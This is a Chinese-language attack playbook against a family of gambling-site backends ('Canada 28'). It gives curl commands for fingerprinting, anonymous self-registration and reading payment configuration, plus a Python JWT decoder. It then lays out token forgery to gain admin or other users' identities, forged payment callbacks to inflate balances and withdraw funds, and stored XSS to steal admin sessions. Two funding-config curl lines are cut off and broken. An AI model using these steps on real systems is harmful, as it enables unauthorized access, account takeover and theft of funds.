# 「加拿大28·庄闲」系博彩资金后端 —— 匿名自注册 + 自描述 JWT + 全资金链路配置暴露

## 适用/前置
- 目标：前端 SPA（「加拿大28·庄闲」「XXX·庄闲」类换皮盘）+ 自研 JSON 后端，端口常见 8888/其他自定义端口。
- 响应统一 `{"ok":true,"data":{...}}` 包裹；会话走 `Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
- 无需邀请码、图形验证码即可注册。
- 代理环境务必 `--noproxy '*'` 直连（本地 mihomo/clash fake-ip 会把 IP 直连劫成 198.18.x.x 导致 502/超时）。

## 步骤与判据

### 1) 指纹
```
curl -sS --noproxy '*' -H 'Accept: application/json' "http://TARGET:PORT/api/recharge/config"
```
返回 JSON（可能 401/403）即说明是 /api 后端而非纯静态壳。

### 2) 匿名自注册（核心阳性点）
```
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
 -d '{"username":"qa<随机>","password":"Test123456"}' \
 "http://TARGET:PORT/api/auth/register"
```
判据：`HTTP 200` + `{"ok":true,"data":{"token":"eyJ...","user":{"id":"u_xxx","username":"...","role":"user","status":"active","balance":0}}}`。
- 用户名撞名会返回错误（如 user exists），加随机后缀重试即可。
- 密码策略一般为 ≥6~8 位含字母数字。

### 3) JWT 自描述特性（提权试探的入口）
token 结构 = `base64url(payload)` + `.` + 弱签名段。解 payload：
```
python3 - <<'PY'
import base64,json
t="<token>"; p=t.split('.')[1]; p+='='*(-len(p)%4)
print(json.loads(base64.urlsafe_b64decode(p)))
PY
# 典型输出：{"uid":"u_mw86gk93l5n1kf","role":"user","exp":1794768024791}
```
- `role`/`uid`/`exp` 全部明文可读 → 值得测：改 `role` 为 `admin`/`stationmaster`、改 `uid` 为他人/管理员 uid 后重放（签名若只是简单 hash/未强验签，可直接伪造；否则记录为负性）。
- 注意 payload 无 `iat`、exp 为毫秒时间戳，属自研弱 token 形态。

### 4) 资金链路配置（新号即可读）
```
curl -sS --noproxy '*' -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
curl -sS --noproxy '*' -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
典型返回：
- recharge：`{"sandbox":true,"balance":0,"channels":[{"key":"wechat","qr":"/uploads/qr_xxxx.png","min":50,"max":700},{"key":"usdt","rate":6.8}]}`
- withdraw：`{"balance":0,"min":100,"max":50000,"feeRate":0.02,"methods":[{"key":"wechat"},{"key":"alipay"}]}`
- 充值二维码可直接 `GET /uploads/qr_xxx.png` 下载（真实收款码，非占位图）。
- `sandbox:true` 说明存在测试模式开关——可能是入账伪造/回调测试面（测：下单→回调/`/api/recharge/confirm` 类接口是否校验签名）。

## 后续深打方向（资金面）
1. 枚举前端 bundle 里的全部 `/api/*` 路由（wallet/order/game/bet/withdraw/kefu upload 等），逐个用新号 token 探权限。
2. 提现闭环：`/api/withdraw/config` 给了 min/max/feeRate/methods → 找提现提交接口，结合改 uid/role 试图以他人或站长身份提现。
3. 充值回调伪造：`sandbox:true` + 已知 channels → 试探 `confirm`/`notify` 接口是否验签，能把 balance 拉高再到提现。
4. `/uploads/` 任意上传（客服上传面）→ 可能同源存储型 XSS 偷管理员/站长会话。

## 失败常见原因
- 返回 502/超时：被本地代理 fake-ip 劫持 → 加 `--noproxy '*'`。
- 注册 400/422：密码策略或用户名格式不符；换符合策略的密码。
- 后续接口 401：Cookie 名不是 `token`，或需 `Authorization: Bearer`，抓一次前端 fetch 确认头名。
- 改 role 后仍 403：服务端有强验签/DB 查 role，改 payload 无效 → 转 IDOR/回调伪造等其他面。
